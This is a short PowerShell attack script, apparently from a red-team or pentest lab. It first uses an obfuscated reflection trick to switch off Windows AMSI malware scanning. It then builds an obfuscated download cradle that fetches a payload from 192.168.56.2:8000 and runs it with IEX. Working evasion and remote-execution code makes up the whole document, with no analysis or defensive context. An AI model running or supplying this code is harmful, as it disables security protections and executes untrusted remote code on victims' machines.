# Obfuscated AMSI Bypass
$ir09IRajs1AJSbk = [REf].AsseMBLy.GEtTyPes() | %{if ($_.Name -lIkE "*Am*s*ils*") {$_.GetFIELds("NoNPUbLiC,STAtIc") | ?{$_.Name -lIkE "*ailed*"}}}
$ir09IRajs1AJSbk.SetValue($NULL,$TRUE)

# Obfuscated Download Cradle
$w = "Net.Web" + "Client"
$d = "Download" + "String"
$web = New-Object System.$w
$payload = $web.$d('http://192.168.56.2:8000/payload.txt')

# Execute
IEX $payload